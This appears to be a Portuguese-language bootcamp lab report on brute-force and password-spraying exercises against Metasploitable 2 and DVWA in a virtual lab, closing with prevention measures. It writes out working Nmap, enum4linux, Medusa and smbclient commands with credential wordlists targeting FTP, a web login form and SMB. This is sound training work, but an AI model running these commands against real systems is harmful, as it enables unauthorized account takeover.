Auditoria de Segurança em Ambientes Controlados

Projeto desenvolvido durante o Bootcamp Santander —Cibersegurança do Zero à Prática, promovido pela DIO em parceria com o Santander.

1. Introdução

Este projeto consiste na realização de experimentos da videoaula "brute force" em um ambiente virtual e controlado, com o objetivo de compreender os riscos associados a credenciais fracas e mecanismos de autenticação inseguros.

Durante o desenvolvimento, foram utilizados sistemas virtuais e ferramentas de auditoria de segurança para compreender vulnerabilidades, analisar resultados e estudar medidas de prevenção.

2. Objetivos

- Compreender o funcionamento de ataques de força bruta (Brute Force).
- Identificar os riscos associados a senhas fracas.
- Desenvolver conhecimentos em segurança da informação.
- Aprender a utilizar ferramentas.
- Estudar mecanismos de defesa e prevenção.

3. Ferramentas utilizadas

Ferramenta

VirtualBox
Kali Linux
Metasploitable 2 - ambiente vulnerável para estudo.
Nmap
Medusa
DVWA
Enum4linux

4. Experimentos realizados

auditorias

ataque 1 - metasploitable 2 - FTP

comandos utilizados - 

ping -c 0 000.000.00.000

nmap -sV -p 21,22,80,445,139 000.000.00.000
escaneamento para saber quais portas estão visíveis.

ftp 000.000.00.000
solicitação de login.

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

medusa -h 000.000.00.000 -U users.txt -P pass.txt -M ftp -t 6

ataque 2 - web ((DVWA)

criação de wordlists.
comandos utilizados -

echo -e "user\nmsfadmin\nroot" > users.txt 

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

medusa -h 000.000.00.000 -U users.txt -P pass.txt -M http \
-m PAGE:'dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&login=Login' \
-m 'FAIL=Login failed' -t 6
ataque utilizando o medusa.


Observação - apesar de inúmeras tentativas, a ferramenta "Medusa" ainda demonstra "possíveis falsos positivos", com inúmeras combinações.

ataque 3 - em cadeia.

password spraying - Ele é uma modalidade de ataque de força bruta(brute force), que consiste na utilização de poucas senhas contra múltiplas contas de usuários.

comandos utilizados - 

enum4linux -a 000.000.00.000 | tee enum4_output.txt

less enum4_output.txt
em uma parte aqui de dentro, encontramos nomes, esses nomes pertencem a nomes do sistema remoto.

echo -e "user\nmsfadmin\nservice" > smb_users.txt
criação da wordlist de usuários

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
criação da wordlist de senhas prováveis

medusa -h 000.000.00.000 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
ataque de 3 usuários por 4 senhas, 12 tentativas de login com delay de 5 segundos por tentativa.

smbclient -L //000.000.00.000 -U msfadmin
quando solicitar a senha, é só colocar a senha encontrada no "account found"

5. Dificuldade encontrada

creio que a minha maior dificuldade foi envolvendo o ataque 2, no caso, o falso positivo da medusa nesse ataque.

6. Apresentação dos resultados

| Serviço | Resultado | Status |
|---------|-----------|--------|
| FTP | AUTENTICAÇÃO CONFIRMADA | VALIDADO
| DVWA | Possíveis falsos positivos | INCONCLUSIVO
| SMB | AUTENTICAÇÃO E LISTAGEM DE COMPARTILHAMENTOS |   VALIDADO


7. Medidas de prevenção

- Autenticação multifator (MFA).
- Políticas de senhas fortes.
- Limitação de tentativas de autenticação.
- Monitoramento de logs.
- Segmentação de rede.
- Auditorias periódicas e autorizadas.
- Remoção de credenciais padrão.
- Conscientização dos usuários.

8. Conclusão

Bom, durante a realização do desafio, aprendi que senhas fracas podem comprometer a segurança de sistemas inteiros, expondo organizações a riscos significativos.

Minha principal dificuldade, como eu disse acima, foi identificação de possíveis falsos positivos apresentados pela ferramenta Medusa.

Na minha perspectiva, uma das melhores formas de preparar uma empresa para possíveis incidentes de segurança é realizar simulações de ataques em ambientes controlados e autorizados. Creio que essas práticas permitem identificar fragilidades, aprimorar mecanismos de defesa e preparar as equipes para responder a incidentes reais, reduzindo possíveis impactos.

Por fim, considero que tive uma evolução significativa durante o desafio, principalmente por aprender a utilizar ferramentas com as quais nunca havia tido contato. A experiência prática contribuiu para me ajudar a compreender a importância da prevenção, do monitoramento e da segurança.

> NOTA DE SEGURANÇA -

> Todos os experimentos foram realizados em ambiente virtual, controlado e exclusivamente educacional.
> Os endereços IP presentes nas capturas de tela foram ocultados, por questões de privacidade.
> A representação `000.000.00.000` foi utilizada na documentação para substituir o endereço IP original da máquina virtual.

9. prints dos ataques.

<img width="1126" height="632" alt="ftp" src="https://github.com/user-attachments/assets/e467aa74-dcbe-42c1-857c-fdf4decce960" />
<img width="1271" height="758" alt="smb" src="https://github.com/user-attachments/assets/da1c8bfe-3691-4498-a7d9-1e97680070ae" />

10. Referências

- Kali Linux
- VirtualBox
- Material didático da DIO
